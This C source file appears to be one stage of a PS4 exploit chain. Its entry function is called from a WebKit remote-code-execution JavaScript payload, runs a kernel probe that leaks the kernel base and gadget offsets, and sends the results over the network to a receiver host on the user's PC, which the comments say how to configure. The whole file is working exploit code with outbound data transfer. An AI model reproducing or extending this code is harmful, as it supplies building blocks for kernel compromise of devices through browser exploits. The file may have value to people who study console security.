// payload_entry.c — webkit RCE entry point
// stage 1: kprobe — find kbase + gadget offsets, exfil to PC receiver
//
// call order (from your JS JIT stub):
//   1. set g_dlsym  (pointer to sceKernelDlsym, from your libkernel resolve)
//   2. call ps4_probe_entry()
//
// FILL: set RECEIVER_HOST to your PC's LAN IP
//       if the PS4 and PC are on the same LAN this is e.g. "192.168.0.118"
//       if routing via forward.py Cloudflare tunnel use the tunnel's IP
//       run `ipconfig` on your PC (Windows) or `ip a` (Linux) to find it

#include "kprobe.h"

// ----------------------------------------------------------------
// FILL: your PC's IP address (string literal, dotted-decimal)
// ----------------------------------------------------------------
#define RECEIVER_HOST  "192.168.0.118"   // FILL — replace X with your PC's last octet
#define RECEIVER_PORT  9999

// from orbis_net.c — call before kprobe_exfil
extern int     orbis_net_init(void);
extern void   *g_dlsym;   // set this to sceKernelDlsym before calling entry

// called from your webkit RCE JS payload via JIT'd native stub
// no C runtime available — no stdlib, no CRT init
void ps4_probe_entry(void) {
    // 1. resolve sceNet* symbols
    //    g_dlsym must be set by your loader before this call:
    //      g_dlsym = (void *)your_resolve("sceKernelDlsym");
    if (orbis_net_init() != 0) {
        // can't send anything without sockets — nothing to do
        return;
    }

    kprobe_result_t result;
    char outbuf[512];

    int rc = kprobe_run(&result);
    if (rc != 0) {
        int n = __builtin_sprintf(outbuf, "error=%d\n", rc);
        kprobe_exfil(RECEIVER_HOST, RECEIVER_PORT, outbuf, (size_t)n);
        return;
    }

    int len = kprobe_serialize(&result, outbuf, sizeof(outbuf));
    kprobe_exfil(RECEIVER_HOST, RECEIVER_PORT, outbuf, (size_t)len);

    // pass kbase forward to dump stage so it doesn't re-derive it
    extern void kdump_set_kbase(uint64_t, uint64_t);
    kdump_set_kbase(result.kbase, result.kern_size);
}
